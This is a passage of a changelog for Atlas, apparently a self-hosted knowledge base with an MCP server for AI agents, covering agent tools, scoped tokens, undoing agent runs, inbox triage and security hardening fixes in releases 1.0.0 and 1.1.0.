- The Settings dialog no longer pieces itself together: a tab is shown once everything
  it needs has loaded (Nodes waits for both of its lists), the previous one staying up
  meanwhile, and only a slow load shows a placeholder. The dialog still fits its
  content, gliding once to the new height instead of jumping.

### Changed
- An OAuth access token is refused on the REST API and in an `/mcp/<token>` URL: its
  audience is the MCP endpoint, as a Bearer header.
- The login page honours a local `next` path (and only a local one) after sign-in.
- Settings → Tokens revokes by identity email, so a token and an OAuth grant sharing a
  name can't be confused.

## [1.1.0] - 2026-10-27

Atlas speaks the stateless MCP `2026-07-28` revision and becomes a place agents can
work in safely: they find the right passage and know how far to trust it, check every
write before and after making it, pick up where they left off, and a whole session of
theirs can be undone in one go.

### Added
- **MCP `2026-07-28`.** The endpoint speaks the stateless revision (version in each
  request's `_meta`, `server/discover`, caching hints, header validation) alongside
  the earlier `initialize`-based ones, on the same URL.
- **Your `AGENTS.md` becomes the server instructions.** Every MCP client receives it
  when it connects, so your conventions follow you into claude.ai, ChatGPT or any
  other assistant (a built-in primer stands in when the mind has none).
- **Tool annotations.** Read-only tools say so (clients can run them without asking);
  `edit_doc`, `delete_doc` and `doc_revert` are flagged destructive.
- **Search an agent can trust.** `search_docs` ranks with BM25 and each hit points at its
  line and heading section, with what to weigh it by: last edit date and editor, the AI
  behind it if any, `stale`, and `contested_with` (docs it was judged to contradict).
- **`grep_docs`**, the 25th tool: exact matching lines (string or regex) across the mind.
- **Partial reads.** `read_doc` takes a line range or a section heading, and reports the
  doc's `version`.
- **Safer, verifiable edits.** `edit_doc` returns the diff and the new version, takes
  `dry_run`, and refuses a `base_version` that is no longer current instead of
  overwriting a concurrent change. `move_doc` takes `dry_run` too.
- **Errors that say what to do.** A wrong path suggests the likely ones; an `old_string`
  that doesn't match quotes the closest passage, an ambiguous one lists its lines.
- **`brief`**: a context pack on a topic in one call, the best section of each relevant
  doc within a token budget, with trust signals and the docs linked around them.
- **`changes_since`**: what changed, net per document, since a cursor the agent keeps
  between sessions.
- **Agent runs, undone in one go.** `agent_runs` groups an agent's consecutive commits
  (same AI, token and person, no pause over 30 minutes); `undo_run` reverts a whole run
  as one commit, all or nothing, putting moved and deleted docs back with their access
  rights. Only the person the agent acted for, or an admin, may undo it. MCP writes now
  name their token in an `X-Atlas-Token` trailer.
- **Scoped tokens.** A token can be limited to `read`, `inbox` and/or `write`, from
  Settings → Tokens or `atlas token create --scope read,inbox`. A scoped token only sees
  the MCP tools it may call, and the REST API answers 403 beyond its scopes.

### Changed
- MCP tools return compact JSON with a matching `structuredContent` (and an
  `outputSchema`); an empty result is an empty list, no longer a sentence. Search
  scores are BM25 floats in the viewer and the REST API too.
- `changelog` and `search_history` now show soft-deleted docs as deletions (and a
  restore as an addition) instead of leaving them out.
- The MCP URL shown when a token is created uses `http://` on localhost.
- `initialize` answers with a revision Atlas actually serves instead of echoing any
  value, and `serverInfo` reports the real engine version.
- The MCP endpoint no longer holds a GET event stream open (it never carried a
  message): GET now answers 405, and notifications answer 202 as the spec requires.

## [1.0.0] - 2026-06-28

The viewer is now strict TypeScript built as real ES modules (esbuild `--bundle`) —
a maintainability milestone with no behaviour change — and this release folds in the
fixes from the first independent security review.

### Added
- **Inbox triage.** Point your agents at upstream noise (mail, alerts, a competitor's
  move, a CI webhook) and they pre-sort it: each item lands as a ready-to-file card
  in a per-person inbox via the new `create_inbox_item` MCP tool, with a suggested
  folder, tags, and the same-subject doc it echoes. You keep / trash / snooze from a
  focused card on the home (keyboard K / X / S / J); Keep files it into your mind with
  the chosen folder and tags. Each person owns their own lane, and the inbox is sealed
  from the build, the tree and the search index.
- Opt-in `[site]` config (`url` / `description` / `og_image`): the build emits a
  `<meta name="description">`, a canonical link and an Open Graph / Twitter card
  when a public URL is set — so a self-hosted mind shares cleanly.
- Offline builds embed an activity-layer snapshot (journal, obsolescence and
  contradiction candidates), so a static export shows the same home the server
  serves live instead of an empty one.
- `atlas dev seed` / `atlas dev inbox` (dev-only): populate a throwaway mind with
  sample inbox items and attributed git activity, so the home Activity card and the
  Inbox are testable without real history or upstream agents.

### Changed
- Contradiction detection reworked. The old typed-value collision finder (which
  flagged dozens of non-issues) gives way to topical tf-idf cosine clusters plus
  three precise deterministic detectors (aligned table-row drift, polarity/negation,
  intra-doc status). The Health card now shows only the solid signals: a value
  divergence between two aligned tables, or a pair your AI has confirmed. The broader
  same-topic clusters stay the AI's on-demand material via the `contradictions` MCP
  tool, so the card surfaces a handful instead of dozens.
- Errors now surface as a styled in-app popup instead of the native `alert()`;
  in an offline build every server-backed action shows a single localized
  "feature disabled offline" notice.
- The "newer version on PyPI" admin check is now **off by default**: a stock instance
  makes zero third-party network calls (opt in with `[server] update_check = true`).

### Fixed
- The contradiction scan is now Unicode-aware (non-latin scripts such as Cyrillic
  or CJK no longer silently return nothing) and provably memory-bounded, so a large
  or markup-heavy mind can no longer run the scan out of memory.
- Git output is decoded as UTF-8 on every platform — accented author names in the
  activity feed and the `→` in move subjects no longer mojibake on Windows.
- Muted UI text now meets WCAG AA contrast, and constellation nodes + toolbar icon
  buttons show a visible keyboard-focus ring.
- The sidebar's boot skeleton no longer lingers below the tree once it has loaded.
- A hardcoded French word no longer leaks into the English history panel, and the
  remotes "N files copied" success message no longer paints into the red error banner.

### Security
- Shared `.html` documents are served **sandboxed** (opaque origin, `sandbox
  allow-scripts`): a shared deck's own JavaScript still runs, but can no longer read a
  logged-in visitor's session — the same isolation the in-app viewer already applies.
- Document paths are escaped at every viewer sink and rejected at creation when they
  contain HTML-injection characters (stored-XSS hardening); a role-less identity now
  defaults to `viewer`, never `admin`; internal errors no longer leak `str(e)` /
  filesystem paths to API clients.
- Concurrent SSE streams are capped (thread-exhaustion DoS); the on-disk JSON store
  takes a cross-process advisory lock around every read-modify-write (no more lost
  updates between the CLI and a running server); 2FA recovery codes gain entropy.
